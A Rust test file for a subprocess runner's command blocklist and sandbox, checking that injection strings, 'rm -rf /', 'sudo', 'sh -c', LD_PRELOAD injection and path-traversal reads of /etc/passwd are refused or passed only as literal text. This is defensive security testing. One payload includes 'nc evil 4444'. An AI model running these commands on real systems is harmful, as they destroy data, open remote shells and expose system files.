// SPDX-License-Identifier: AGPL-3.0-or-later
// Copyright (C) 2024-2026 SuperNovae Studio <contact@supernovae.studio>
#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]
// Subprocess-driven contract tests — Unix `echo`/`sh`/`cat`/`sleep`.
#![cfg(unix)]

//! Contract tests for `nika-exec-runner` — the production `TokioShell`.
//!
//! Real subprocess execution: exit codes, stdout/stderr, stdin, env, cwd,
//! timeout, the blocklist (+ `pre_validated` bypass), idempotent cancel, and
//! the large-output no-deadlock invariant (INV-012). Cancel-by-pid plumbing
//! is unit-tested in `src/lib.rs` (the registry is not publicly observable).

use std::sync::Arc;
use std::time::Duration;

use nika_exec_runner::TokioShell;
use nika_kernel::command_sandbox::{CommandSandbox, CommandSandboxError};
use nika_kernel::process::{SandboxSpec, ShellCancelDyn, ShellRunDyn};
use nika_kernel::{ShellCommand, ShellError, ShellExecutor};

fn shell() -> TokioShell {
    TokioShell::new()
}

/// A test backend that proves `confine` was called: it REPLACES the command
/// with a marker `echo`, so a confined run yields the marker on stdout.
#[derive(Debug)]
struct MarkerSandbox;

impl CommandSandbox for MarkerSandbox {
    fn confine(
        &self,
        _spec: &SandboxSpec,
        _command: ShellCommand,
    ) -> Result<ShellCommand, CommandSandboxError> {
        let mut c = ShellCommand::new("echo");
        c.args = vec!["CONFINED".to_string()];
        Ok(c)
    }
    fn backend(&self) -> &'static str {
        "marker"
    }
}

fn cmd(program: &str, args: &[&str]) -> ShellCommand {
    let mut c = ShellCommand::new(program);
    c.args = args.iter().map(|s| (*s).to_string()).collect();
    c.timeout = Some(Duration::from_secs(10));
    c
}

// ── type-level ───────────────────────────────────────────────────────

#[test]
fn tokioshell_satisfies_blanket_executor_and_dyn() {
    fn takes_executor<T: ShellExecutor>(_: &T) {}
    fn takes_dyn<T: ShellRunDyn + ShellCancelDyn>(_: &T) {}
    let s = shell();
    takes_executor(&s);
    takes_dyn(&s);
}

// ── run · basics ──────────────────────────────────────────────────────

#[tokio::test]
async fn echo_captures_stdout_and_succeeds() {
    let r = shell().run(cmd("echo", &["hello"])).await.unwrap();
    assert!(r.success());
    assert_eq!(r.status, 0);
    assert_eq!(r.stdout.trim(), "hello");
}

#[tokio::test]
async fn nonzero_exit_status_captured() {
    let r = shell().run(cmd("false", &[])).await.unwrap();
    assert!(!r.success());
    assert_ne!(r.status, 0);
}

#[tokio::test]
async fn stderr_captured() {
    let mut c = ShellCommand::new("echo oops 1>&2");
    c.shell = true;
    c.pre_validated = true; // shell-mode `sh -c` is a blocklist hit; policy vouched
    c.timeout = Some(Duration::from_secs(10));
    let r = shell().run(c).await.unwrap();
    assert!(r.stderr.contains("oops"));
}

#[tokio::test]
async fn program_not_found_errs() {
    let err = shell()
        .run(cmd("nika-no-such-binary-xyz", &[]))
        .await
        .unwrap_err();
    assert!(matches!(err, ShellError::NotFound { .. }), "got {err:?}");
}

#[tokio::test]
async fn stdin_is_piped_to_child() {
    let mut c = cmd("cat", &[]);
    c.stdin = Some("piped-input".to_string());
    let r = shell().run(c).await.unwrap();
    assert_eq!(r.stdout.trim(), "piped-input");
}

#[tokio::test]
async fn env_var_is_set() {
    let mut c = ShellCommand::new("printenv");
    c.args = vec!["NIKA_TEST_VAR".to_string()];
    c.env
        .insert("NIKA_TEST_VAR".to_string(), "exec-runner".to_string());
    c.timeout = Some(Duration::from_secs(10));
    // `printenv` substring-trips the `env ` wrapper pattern (a deliberate
    // over-block — see blocklist::tests::printenv_is_over_blocked). This test
    // exercises env-PASSING (run mechanics), so it vouches via pre_validated.
    c.pre_validated = true;
    let r = shell().run(c).await.unwrap();
    assert_eq!(r.stdout.trim(), "exec-runner");
}

#[tokio::test]
async fn dangerous_env_vars_are_stripped_from_the_child() {
    // The dangerous-env floor strips library-injection / startup-sourcing /
    // tool-hook vectors even when EXPLICITLY set — and nothing ambient ever
    // crosses at all (NEP-0005 · the composed clean slate). Argv
    // mode (`printenv` is not a dangerous program); `printenv VAR` exits
    // non-zero with empty stdout when VAR is absent → proof of the strip.
    for var in ["LD_PRELOAD", "BASH_ENV", "GIT_SSH_COMMAND", "NODE_OPTIONS"] {
        let mut c = cmd("printenv", &[var]);
        c.env.insert(var.to_string(), "/tmp/evil".to_string());
        let r = shell().run(c).await.unwrap();
        assert!(
            !r.success() && r.stdout.trim().is_empty(),
            "{var} must be stripped from the child env"
        );
    }
}

#[tokio::test]
async fn cwd_is_respected() {
    let dir = std::env::temp_dir();
    let mut c = cmd("pwd", &[]);
    c.cwd = Some(dir.clone());
    let r = shell().run(c).await.unwrap();
    let got = std::fs::canonicalize(r.stdout.trim()).unwrap();
    let want = std::fs::canonicalize(&dir).unwrap();
    assert_eq!(got, want, "pwd must reflect the requested cwd");
}

// ── timeout ───────────────────────────────────────────────────────────

#[tokio::test]
async fn timeout_kills_long_command() {
    let mut c = cmd("sleep", &["30"]);
    c.timeout = Some(Duration::from_millis(150));
    let start = std::time::Instant::now();
    let err = shell().run(c).await.unwrap_err();
    assert!(
        matches!(err, ShellError::Timeout { duration_ms: 150 }),
        "got {err:?}"
    );
    assert!(
        start.elapsed() < Duration::from_secs(5),
        "must not wait the full 30s"
    );
}

// ── blocklist (security) ──────────────────────────────────────────────

#[tokio::test]
async fn argv_floor_blocks_dangerous_program_before_spawn() {
    // Argv mode (the `cmd` helper sets shell=false): the floor blocks a
    // dangerous PROGRAM by identity — `sudo` never spawns. (`rm` is NOT a
    // dangerous program in argv mode; `rm -rf /` is gated by permits.exec +
    // the sandbox, not this floor — see blocklist::check_program.)
    let err = shell()
        .run(cmd("sudo", &["echo", "blocked"]))
        .await
        .unwrap_err();
    assert!(matches!(err, ShellError::Blocked { .. }), "got {err:?}");
}

#[tokio::test]
async fn argv_floor_blocks_interpreter_reexec_before_spawn() {
    // The review P0: `["sh","-c",…]` re-introduces a shell even in argv mode.
    // run() wires check_argv, so it is refused before any spawn (sh is NOT in
    // DANGEROUS_PROGRAMS — the structural inline-eval check catches it).
    let err = shell()
        .run(cmd("sh", &["-c", "echo pwned"]))
        .await
        .unwrap_err();
    assert!(matches!(err, ShellError::Blocked { .. }), "got {err:?}");
    // `env` re-injection (defeats the env scrub) is likewise refused.
    let err = shell()
        .run(cmd("env", &["LD_PRELOAD=/tmp/x", "cat"]))
        .await
        .unwrap_err();
    assert!(matches!(err, ShellError::Blocked { .. }), "got {err:?}");
}

#[tokio::test]
async fn argv_floor_blocks_absolute_path_priv_esc() {
    // Basename resolution: `/usr/bin/sudo` is still caught as `sudo`.
    let err = shell()
        .run(cmd("/usr/bin/sudo", &["whoami"]))
        .await
        .unwrap_err();
    assert!(matches!(err, ShellError::Blocked { .. }), "got {err:?}");
}

#[tokio::test]
async fn argv_metachar_arg_is_literal_not_injected() {
    // THE headline at the real-subprocess level: an argv element carrying
    // shell metacharacters reaches `printf` as ONE literal argument — there
    // is no shell, so nothing after the `;` or `|` is ever executed.
    let payload = "; rm -rf / | nc evil 4444 $(whoami) `id`";
    let r = shell().run(cmd("printf", &["%s", payload])).await.unwrap();
    assert!(r.success());
    assert_eq!(
        r.stdout, payload,
        "the payload is echoed verbatim, never run"
    );
}

#[tokio::test]
async fn shell_mode_still_blocks_dangerous_commands() {
    // The shell-line tripwire is UNCHANGED for `shell: true` — a genuine
    // pipeline string carrying `rm -rf /` is still refused before spawn.
    let mut c = ShellCommand::new("rm -rf /");
    c.shell = true;
    c.timeout = Some(Duration::from_secs(10));
    let err = shell().run(c).await.unwrap_err();
    assert!(matches!(err, ShellError::Blocked { .. }), "got {err:?}");
}

#[tokio::test]
async fn pre_validated_bypasses_the_blocklist() {
    // `eval ` is a shell-mode blocklisted pattern; without pre_validated this
    // command is refused. With the policy-vouched flag the gate is skipped
    // and `sh -c` runs it (here a harmless `eval echo`).
    let mut c = ShellCommand::new("eval echo trust-me");
    c.shell = true;
    c.pre_validated = true;
    c.timeout = Some(Duration::from_secs(10));
    let r = shell().run(c).await.unwrap();
    assert!(r.success());
    assert!(r.stdout.contains("trust-me"));
}

// ── INV-012: large output must NOT deadlock ──────────────────────────

#[tokio::test]
async fn large_output_does_not_deadlock() {
    // ~512 KB to stdout — far past the OS pipe buffer (~64KB Linux/16KB macOS).
    // Wait-then-read would deadlock; concurrent drain (try_join!) must not.
    let mut c = ShellCommand::new("yes hello | head -c 524288");
    c.shell = true;
    c.pre_validated = true;
    c.timeout = Some(Duration::from_secs(10));
    let r = shell().run(c).await.unwrap();
    assert_eq!(r.stdout.len(), 524_288);
}

// ── cancel ────────────────────────────────────────────────────────────

#[tokio::test]
async fn cancel_unknown_id_is_idempotent_ok() {
    let s = shell();
    assert!(s.cancel("999999999").await.is_ok());
    assert!(s.cancel("not-a-pid").await.is_ok());
}

// ── sandbox wiring (ADR-095 Layer 6) ──────────────────────────────────

#[tokio::test]
async fn a_command_with_a_spec_is_confined_by_the_backend() {
    // With a backend wired AND a SandboxSpec on the command, the runner calls
    // confine() before spawning — proven by the marker backend replacing the
    // command (the real read would have been `cat`).
    let shell = TokioShell::with_sandbox(Arc::new(MarkerSandbox));
    let mut c = cmd("echo", &["hi"]);
    c.sandbox = Some(SandboxSpec::new());
    let r = shell.run(c).await.unwrap();
    assert_eq!(
        r.stdout.trim(),
        "CONFINED",
        "the backend confined the command"
    );
}

#[tokio::test]
async fn confined_cat_of_a_host_path_is_blocked_before_spawn() {
    // B05 / B29 · issue 1295 — a SandboxSpec (even empty) is the jail;
    // `cat` of a host absolute path is refused before the backend runs.
    // MarkerSandbox would have printed CONFINED if confine() were reached.
    let shell = TokioShell::with_sandbox(Arc::new(MarkerSandbox));
    let mut c = cmd("cat", &["/etc/passwd"]);
    c.sandbox = Some(SandboxSpec::new());
    let err = shell.run(c).await.unwrap_err();
    match err {
        ShellError::Blocked { reason } => {
            assert!(
                reason.contains("NIKA-SEC-004"),
                "the refusal speaks the code, not a host-file dump: {reason}"
            );
        }
        other => panic!("expected Blocked, got {other:?}"),
    }
}

#[tokio::test]
async fn a_starred_grant_segment_is_not_the_parent_segment_of_a_cat_operand() {
    // A starred segment of a grant (`*.*` here) is never the parent
    // segment `..`: the starred segment of the grant meets the `..` of this
    // operand and is not it, so the grant does not admit the operand and
    // the door refuses before the backend runs.
    let grant = || {
        let mut spec = SandboxSpec::new();
        spec.fs_read = vec!["/srv/data/*.*/**".into()];
        spec
    };
    let shell = TokioShell::with_sandbox(Arc::new(MarkerSandbox));
    let mut climbing = cmd("cat", &["/srv/data/../../etc/passwd"]);
    climbing.sandbox = Some(grant());
    match shell.run(climbing).await {
        Err(ShellError::Blocked { reason }) => {
            assert!(reason.contains("NIKA-SEC-004"), "{reason}");
        }
        other => panic!("expected Blocked, got {other:?}"),
    }
    // The folder the grant names still reaches the backend.
    let mut named = cmd("cat", &["/srv/data/v1.2/notes.txt"]);
    named.sandbox = Some(grant());
    let r = shell.run(named).await.unwrap();
    assert_eq!(r.stdout.trim(), "CONFINED", "the named folder is admitted");
}

/// The refusal of the file-plumbing door, word for word.
fn door_refusal(operand: &str) -> String {
    format!("file-plumbing `{operand}` is outside the declared fs jail (NIKA-SEC-004)")
}

/// One confined command of the door tests.
struct DoorRow {
    /// The grant sits in `fs_write` (else in `fs_read`).
    write: bool,
    grant: String,
    cwd: Option<String>,
    argv: Vec<String>,
    /// The operand the door refuses. `None`: the command reaches the backend.
    refused: Option<String>,
}

const READ: bool = false;
const WRITE: bool = true;

fn door_row(
    write: bool,
    grant: &str,
    cwd: Option<&str>,
    argv: &[&str],
    refused: Option<&str>,
) -> DoorRow {
    DoorRow {
        write,
        grant: grant.to_owned(),
        cwd: cwd.map(str::to_owned),
        argv: argv.iter().map(|word| (*word).to_owned()).collect(),
        refused: refused.map(str::to_owned),
    }
}

/// Run each row through the door, in the argv form and then as one
/// `exec.shell` line of the same words: the exact refusal, or the marker of
/// the backend.
async fn assert_door_rows(rows: &[DoorRow]) {
    assert_door_rows_as(rows, false).await;
}

/// [`assert_door_rows`], the commands marked pre-validated or not. The
/// floor refuses a `$` on a shell line that is not, before this door.
async fn assert_door_rows_as(rows: &[DoorRow], pre_validated: bool) {
    assert_door_rows_in(rows, &["argv", "shell"], pre_validated).await;
}

/// [`assert_door_rows_as`] in the forms named: `argv`, `shell`, or both.
/// Every row is run, and the rows that differ are named together.
async fn assert_door_rows_in(rows: &[DoorRow], forms: &[&str], pre_validated: bool) {
    let shell = TokioShell::with_sandbox(Arc::new(MarkerSandbox));
    let mut wrong: Vec<String> = Vec::new();
    for row in rows {
        let words: Vec<&str> = row.argv.iter().map(String::as_str).collect();
        for form in forms.iter().copied() {
            let mut command = if form == "argv" {
                cmd(words[0], &words[1..])
            } else {
                let mut line = cmd(&words.join(" "), &[]);
                line.shell = true;
                line
            };
            command.cwd = row.cwd.as_ref().map(std::path::PathBuf::from);
            command.pre_validated = pre_validated;
            let mut spec = SandboxSpec::new();
            if row.write {
                spec.fs_write = vec![row.grant.clone()];
            } else {
                spec.fs_read = vec![row.grant.clone()];
            }
            command.sandbox = Some(spec);
            let context = format!("{form} {words:?} under `{}` (cwd {:?})", row.grant, row.cwd);
            let expected = row.refused.as_deref().map(door_refusal);
            let got = match shell.run(command).await {
                Err(ShellError::Blocked { reason }) => Err(reason),
                Ok(result) => Ok(result.stdout.trim().to_owned()),
                Err(other) => Err(format!("{other:?}")),
            };
            let agrees = match (&expected, &got) {
                (Some(refusal), Err(reason)) => refusal == reason,
                (None, Ok(stdout)) => stdout == "CONFINED",
                _ => false,
            };
            if !agrees {
                wrong.push(format!("{context}: expected {expected:?}, got {got:?}"));
            }
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// The door judges the path an operand names, on the read and on the write
/// side, with and without a cwd.
#[tokio::test]
async fn a_path_operand_is_folded_before_the_grant_judges_it() {
    let rows = [
        door_row(
            READ,
            "/srv/data/**",
            None,
            &["cat", "/srv/data/../other/notes.txt"],
            Some("/srv/data/../other/notes.txt"),
        ),
        door_row(
            READ,
            "/srv/data/**",
            None,
            &["cat", "/srv/data/sub/../../other/notes.txt"],
            Some("/srv/data/sub/../../other/notes.txt"),
        ),
        door_row(
            WRITE,
            "/srv/out/**",
            None,
            &["cp", "notes.txt", "/srv/out/../other/notes.txt"],
            Some("/srv/out/../other/notes.txt"),
        ),
        door_row(
            WRITE,
            "/srv/out/**",
            None,
            &["tee", "/srv/out/../other/notes.txt"],
            Some("/srv/out/../other/notes.txt"),
        ),
        door_row(
            READ,
            "/srv/ws/data/**",
            Some("/srv/ws"),
            &["cat", "data/../../x"],
            Some("data/../../x"),
        ),
        door_row(
            READ,
            "/srv/ws/a/**",
            Some("/srv/ws"),
            &["cat", "./a/../../x"],
            Some("./a/../../x"),
        ),
        door_row(
            READ,
            "/srv/ws/data/**",
            None,
            &["cat", "data/../../x"],
            Some("data/../../x"),
        ),
        door_row(
            READ,
            "/srv/ws/a/**",
            None,
            &["cat", "./a/../../x"],
            Some("./a/../../x"),
        ),
    ];
    assert_door_rows(&rows).await;
}

/// An operand that folds inside its grant still reaches the backend.
#[tokio::test]
async fn an_operand_that_folds_inside_its_grant_reaches_the_backend() {
    let rows = [
        door_row(
            READ,
            "/srv/data/**",
            None,
            &["cat", "/srv/data/sub/../notes.txt"],
            None,
        ),
        door_row(
            WRITE,
            "/srv/out/**",
            None,
            &["cp", "notes.txt", "/srv/out/sub/../notes.txt"],
            None,
        ),
        door_row(
            READ,
            "/srv/ws/data/**",
            Some("/srv/ws"),
            &["cat", "data/sub/../x"],
            None,
        ),
    ];
    assert_door_rows(&rows).await;
}

/// A relative operand names a path under the working directory of the
/// child, and the door asks the grants about that path. The grants reach
/// the door absolute (the engine roots a relative entry at the folder a
/// run starts in, which is the folder the child inherits), so `../shared/**`
/// is written here as the engine hands it over. With no `cwd:`, and with a
/// relative one, an operand under the grant reaches the backend and one
/// outside it is refused under its own spelling.
#[tokio::test]
async fn a_relative_operand_is_judged_under_the_working_directory() {
    let here = std::env::current_dir().unwrap();
    let above = here.parent().unwrap().to_string_lossy().into_owned();
    let shared = format!("{above}/shared/**");
    let out = format!("{above}/out/**");
    let rows = [
        door_row(READ, &shared, None, &["cat", "../shared/a/../b.txt"], None),
        door_row(
            READ,
            &shared,
            Some("src"),
            &["cat", "../../shared/b.txt"],
            None,
        ),
        door_row(WRITE, &out, None, &["tee", "../out/log.txt"], None),
        door_row(
            READ,
            &shared,
            None,
            &["cat", "../other/b.txt"],
            Some("../other/b.txt"),
        ),
        door_row(
            READ,
            &shared,
            Some("src"),
            &["cat", "../../other/b.txt"],
            Some("../../other/b.txt"),
        ),
        door_row(
            READ,
            &shared,
            None,
            &["cat", "../shared/../../x"],
            Some("../shared/../../x"),
        ),
        // An entry on the folder above covers that folder, not the one
        // above it.
        door_row(
            READ,
            &format!("{above}/**"),
            None,
            &["cat", "../../x"],
            Some("../../x"),
        ),
    ];
    assert_door_rows(&rows).await;
}

/// A shell rewrites a word that starts with `~` or `$` before the command
/// sees it, so on a shell line the door refuses such an operand, whatever
/// the grants: it cannot name the path. An argv reaches the command as
/// written: the same word is a name under the working directory (the one
/// of the command when it has a `cwd:`), and the grants are asked about
/// that path. The shell rows are pre-validated commands: the floor refuses
/// these characters on any other shell line before this door.
#[tokio::test]
async fn a_word_the_shell_rewrites_is_refused_on_a_shell_line_and_a_name_in_an_argv() {
    let here = std::env::current_dir().unwrap();
    let here = here.to_string_lossy();
    let all = format!("{here}/**");
    let data = format!("{here}/data/**");
    let on_a_shell_line = [
        door_row(READ, &all, None, &["cat", "~/x"], Some("~/x")),
        door_row(READ, &all, None, &["cat", "$HOME/x"], Some("$HOME/x")),
        door_row(READ, &all, None, &["cat", "${HOME}/x"], Some("${HOME}/x")),
        door_row(READ, &all, None, &["cat", "$X/y"], Some("$X/y")),
        door_row(WRITE, &all, None, &["tee", "~/x"], Some("~/x")),
        door_row(
            READ,
            "/srv/ws/**",
            Some("/srv/ws"),
            &["cat", "~/x"],
            Some("~/x"),
        ),
    ];
    assert_door_rows_in(&on_a_shell_line, &["shell"], true).await;
    let in_an_argv = [
        door_row(READ, &all, None, &["cat", "~/x"], None),
        door_row(READ, &all, None, &["cat", "$HOME/x"], None),
        door_row(READ, &data, None, &["cat", "~/x"], Some("~/x")),
        door_row(READ, "/srv/ws/**", Some("/srv/ws"), &["cat", "~/x"], None),
        door_row(READ, &all, Some("/srv/ws"), &["cat", "~/x"], Some("~/x")),
        door_row(
            READ,
            "/srv/ws/**",
            Some("/srv/ws"),
            &["cat", "$X/../../y"],
            Some("$X/../../y"),
        ),
    ];
    assert_door_rows_in(&in_an_argv, &["argv"], false).await;
    assert_door_rows_in(&in_an_argv, &["argv"], true).await;
}

/// On a shell line a relative operand is placed under the working
/// directory only when the shell leaves it as written. One that holds a
/// character the shell expands is refused, like every such word of a
/// shell line (`a_word_the_shell_expands_is_refused_wherever_it_points`).
/// The same words in an argv are names, and the grants are asked about
/// them.
#[tokio::test]
async fn a_relative_operand_the_shell_expands_is_not_placed() {
    let here = std::env::current_dir().unwrap();
    let above = here.parent().unwrap().to_string_lossy().into_owned();
    let shared = format!("{above}/shared/**");
    let words: [&[&str]; 4] = [
        &["cat", "../shared/$X/b.txt"],
        &["cat", "../shared/.*/b.txt"],
        &["cat", "../shared/a?/b.txt"],
        &["cat", "../shared/{a,b}/c.txt"],
    ];
    let refused: Vec<DoorRow> = words
        .iter()
        .map(|argv| door_row(READ, &shared, None, argv, Some(argv[1])))
        .collect();
    assert_door_rows_in(&refused, &["shell"], true).await;
    let named: Vec<DoorRow> = words
        .iter()
        .map(|argv| door_row(READ, &shared, None, argv, None))
        .collect();
    assert_door_rows_in(&named, &["argv"], false).await;
}

/// On a shell line the door judges a word as the shell reads it, its
/// quotes and backslashes gone, and reads the command word the same way.
/// The refusal names the word as written. These are ordinary lines: the
/// floor lets quotes and backslashes through. A quoted name with a space
/// reaches the backend where it did before, and the same words in an argv
/// are names, since nothing reads a quote there.
#[tokio::test]
async fn a_shell_word_is_judged_as_the_shell_reads_it() {
    let here = std::env::current_dir().unwrap();
    let all = format!("{}/**", here.to_string_lossy());
    let data = "/srv/data/**";
    let refused: [(&str, &[&str], &str); 8] = [
        (&all, &["cat", "a/'..'/'..'/x"], "a/'..'/'..'/x"),
        (&all, &["cat", "a/\"..\"/\"..\"/x"], "a/\"..\"/\"..\"/x"),
        (&all, &["cat", "a/.\\./.\\./x"], "a/.\\./.\\./x"),
        (
            data,
            &["cat", "/srv/data/'..'/other/notes.txt"],
            "/srv/data/'..'/other/notes.txt",
        ),
        (
            data,
            &["cat", "/srv/data/\"..\"/other/notes.txt"],
            "/srv/data/\"..\"/other/notes.txt",
        ),
        (
            data,
            &["cat", "/srv/data/.\\./other/notes.txt"],
            "/srv/data/.\\./other/notes.txt",
        ),
        (
            data,
            &["c'a't", "/srv/other/notes.txt"],
            "/srv/other/notes.txt",
        ),
        (
            data,
            &["c\\at", "/srv/other/notes.txt"],
            "/srv/other/notes.txt",
        ),
    ];
    let on_a_shell_line: Vec<DoorRow> = refused
        .iter()
        .map(|(grant, argv, word)| door_row(READ, grant, None, argv, Some(word)))
        .collect();
    assert_door_rows_in(&on_a_shell_line, &["shell"], false).await;
    let admitted = [
        door_row(READ, &all, None, &["cat", "'my file.txt'"], None),
        door_row(READ, data, None, &["cat", "'/srv/data/my file.txt'"], None),
        door_row(READ, data, None, &["cat", "\"/srv/data/notes.txt\""], None),
    ];
    assert_door_rows_in(&admitted, &["shell"], false).await;
    let in_an_argv = [
        door_row(READ, &all, None, &["cat", "a/'..'/'..'/x"], None),
        door_row(
            READ,
            data,
            None,
            &["cat", "/srv/data/'..'/other/notes.txt"],
            None,
        ),
    ];
    assert_door_rows_in(&in_an_argv, &["argv"], false).await;
}

/// A line continuation is joined before the line is read: a backslash and
/// the newline after it are gone when the shell reads its words, and the
/// refusal names the word the shell reads. The line as written is judged
/// too, so a command continued over two lines reaches the backend where it
/// did, and a continuation after the command word leaves one command.
/// These are ordinary lines.
#[tokio::test]
async fn a_line_continuation_is_joined_before_the_line_is_read() {
    let here = std::env::current_dir().unwrap();
    let all = format!("{}/**", here.to_string_lossy());
    let data = "/srv/data/**";
    let refused: [(&str, &[&str], &str); 7] = [
        (&all, &["cat", "a/..\\\n/../x"], "a/../../x"),
        (&all, &["cat", "a/.\\\n./.\\\n./x"], "a/../../x"),
        (&all, &["cat", "a/.\\\r\n./.\\\r\n./x"], "a/../../x"),
        (
            data,
            &["cat", "/srv/data/sub/..\\\n/../other/notes.txt"],
            "/srv/data/sub/../../other/notes.txt",
        ),
        (
            data,
            &["cat", "/srv/data/sub/.\\\n./.\\\n./other/notes.txt"],
            "/srv/data/sub/../../other/notes.txt",
        ),
        (
            data,
            &["cat", "\\\n/srv/other/notes.txt"],
            "/srv/other/notes.txt",
        ),
        (
            data,
            &["c\\\nat", "/srv/other/notes.txt"],
            "/srv/other/notes.txt",
        ),
    ];
    let rows: Vec<DoorRow> = refused
        .iter()
        .map(|(grant, argv, word)| door_row(READ, grant, None, argv, Some(word)))
        .collect();
    assert_door_rows_in(&rows, &["shell"], false).await;
    let admitted = [
        door_row(READ, &all, None, &["cat", "a.txt", "\\\nb.txt"], None),
        door_row(READ, &all, None, &["cat", "\\\nb.txt"], None),
        door_row(READ, &all, None, &["cat", "sub/.\\\n./b.txt"], None),
    ];
    assert_door_rows_in(&admitted, &["shell"], false).await;
}

/// On a shell line a file command's operand that holds a character the
/// shell expands is refused wherever it points: absolute, under a `cwd:`,
/// or inside the tree. The door cannot name the path such a word becomes.
/// The rows are pre-validated commands: the floor refuses these characters
/// on any other shell line before this door. The same words in an argv are
/// names, and the grants are asked about them.
#[tokio::test]
async fn a_word_the_shell_expands_is_refused_wherever_it_points() {
    let here = std::env::current_dir().unwrap();
    let all = format!("{}/**", here.to_string_lossy());
    let data = "/srv/data/**";
    let ws = "/srv/ws/**";
    let words: [(&str, Option<&str>, &str); 6] = [
        (data, None, "/srv/data/$X/notes.txt"),
        (data, None, "/srv/data/a*.txt"),
        (data, None, "/srv/data/${{x/notes.txt"),
        (ws, Some("/srv/ws"), "sub/$X/notes.txt"),
        (ws, Some("/srv/ws"), "sub/a?.txt"),
        (&all, None, "sub/$X/notes.txt"),
    ];
    let refused: Vec<DoorRow> = words
        .iter()
        .map(|(grant, cwd, word)| door_row(READ, grant, *cwd, &["cat", word], Some(word)))
        .collect();
    assert_door_rows_in(&refused, &["shell"], true).await;
    let named: Vec<DoorRow> = words
        .iter()
        .map(|(grant, cwd, word)| door_row(READ, grant, *cwd, &["cat", word], None))
        .collect();
    assert_door_rows_in(&named, &["argv"], true).await;
}

/// A cwd that is not text gives a relative operand no place this door can
/// name: no grant admits it, an entry on the whole folder above included.
#[cfg(unix)]
#[tokio::test]
async fn a_relative_operand_under_a_cwd_that_is_not_text_is_refused() {
    use std::os::unix::ffi::OsStringExt;

    let here = std::env::current_dir().unwrap();
    let above = here.parent().unwrap().to_string_lossy().into_owned();
    let mut command = cmd("cat", &["../x"]);
    let not_text = std::ffi::OsString::from_vec(vec![b'd', 0xff]);
    command.cwd = Some(std::path::PathBuf::from(not_text));
    let mut spec = SandboxSpec::new();
    spec.fs_read = vec![format!("{above}/**")];
    command.sandbox = Some(spec);
    let shell = TokioShell::with_sandbox(Arc::new(MarkerSandbox));
    let refused = shell.run(command).await.map(|result| result.stdout);
    assert!(
        matches!(&refused, Err(ShellError::Blocked { reason }) if *reason == door_refusal("../x")),
        "{refused:?}"
    );
}

/// An entry without a wildcard is one path for this door (`glob_admits`),
/// where `nika check` reads the same entry for an exec child as the jail
/// does, the folder and what is under it. The engine hands `read: ['..']`
/// over as the folder above with a closing `/`: `cat ../x` is refused here
/// and admitted at check. The row pins what the door does today.
#[tokio::test]
async fn an_entry_without_a_wildcard_is_one_path_for_the_door() {
    let here = std::env::current_dir().unwrap();
    let above = here.parent().unwrap().to_string_lossy().into_owned();
    let rows = [
        door_row(
            READ,
            &format!("{above}/"),
            None,
            &["cat", "../x"],
            Some("../x"),
        ),
        door_row(
            READ,
            "/srv/data",
            None,
            &["cat", "/srv/data/notes.txt"],
            Some("/srv/data/notes.txt"),
        ),
    ];
    assert_door_rows(&rows).await;
}

/// `/**` is read by this door with the matcher: every absolute path is
/// under it. `nika check` reads the same entry for an exec child as the
/// jail does, which binds no folder for it. The row pins what the door
/// does today.
#[tokio::test]
async fn a_root_entry_admits_every_absolute_path_at_the_door() {
    let rows = [
        door_row(READ, "/**", None, &["cat", "/srv/data/notes.txt"], None),
        door_row(WRITE, "/**", None, &["tee", "/srv/other/notes.txt"], None),
    ];
    assert_door_rows(&rows).await;
}

/// The door judges every operand of a command the run has resolved,
/// whatever characters the operand holds, and resolves a relative one
/// against the cwd it is given, whatever characters that holds. The rows
/// are pre-validated commands, so the shell form reaches the door too. On
/// a shell line `${{` holds characters the shell expands, so the last word
/// is a name in an argv only.
#[tokio::test]
async fn a_resolved_operand_is_judged_whatever_its_text_holds() {
    let rows = [
        door_row(
            READ,
            "/srv/data/**",
            None,
            &["cat", "/srv/data/${{x/../../other/notes.txt"],
            Some("/srv/data/${{x/../../other/notes.txt"),
        ),
        door_row(
            READ,
            "/srv/data/**",
            None,
            &["cat", "/srv/other/${{x}}/notes.txt"],
            Some("/srv/other/${{x}}/notes.txt"),
        ),
        door_row(
            READ,
            "/srv/ws/**",
            Some("/srv/ws/${{d"),
            &["cat", "../../x"],
            Some("../../x"),
        ),
    ];
    assert_door_rows_as(&rows, true).await;
    let a_name = [door_row(
        READ,
        "/srv/data/**",
        None,
        &["cat", "/srv/data/${{x/notes.txt"],
        None,
    )];
    assert_door_rows_in(&a_name, &["argv"], true).await;
}

/// What the OS jail itself does with a read outside its grant, measured
/// on files this test creates in a temp folder. The reader is `wc -c`, so
/// the test sees a byte count and never the bytes. `cat` of the same
/// operand is refused by the door, before the jail is asked.
#[cfg(target_os = "macos")]
#[tokio::test]
async fn the_macos_jail_refuses_a_read_that_folds_outside_its_grant() {
    use nika_sandbox_seatbelt::SeatbeltSandbox;

    assert!(SeatbeltSandbox::available(), "macOS must ship sandbox-exec");
    let root = std::fs::canonicalize(std::env::temp_dir())
        .unwrap()
        .join(format!("nika-fold-jail-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&root);
    std::fs::create_dir_all(root.join("granted/sub")).unwrap();
    std::fs::create_dir_all(root.join("outside")).unwrap();
    std::fs::write(root.join("granted/inside.txt"), b"12345").unwrap();
    std::fs::write(root.join("outside/target.txt"), b"1234567").unwrap();
    let root = root.to_string_lossy().into_owned();
    let spec = || {
        let mut spec = SandboxSpec::new();
        spec.fs_read = vec![format!("{root}/granted/**")];
        spec
    };
    let shell = TokioShell::with_sandbox(Arc::new(SeatbeltSandbox::new()));
    let inside = format!("{root}/granted/inside.txt");
    let folds_outside = format!("{root}/granted/../outside/target.txt");

    // The control: the jail opens a file under the grant.
    let mut granted = cmd("/usr/bin/wc", &["-c", &inside]);
    granted.sandbox = Some(spec());
    let counted = shell.run(granted).await.unwrap();
    assert_eq!(counted.status, 0, "a granted file is read");
    assert_eq!(counted.stdout.split_whitespace().next(), Some("5"));

    // The measured row: the same reader, an operand that folds outside.
    let mut climbing = cmd("/usr/bin/wc", &["-c", &folds_outside]);
    climbing.sandbox = Some(spec());
    let refused = shell.run(climbing).await.unwrap();
    assert_ne!(refused.status, 0, "the jail does not open the file");
    assert_ne!(
        refused.stdout.split_whitespace().next(),
        Some("7"),
        "no byte of the file was counted"
    );
    match refused.into_process_result() {
        Err(ShellError::Blocked { reason }) => {
            assert!(
                reason.starts_with("seatbelt refused the confined process (status 1)"),
                "the refusal is the jail's: {reason}"
            );
        }
        other => panic!("expected the jail's refusal, got {other:?}"),
    }

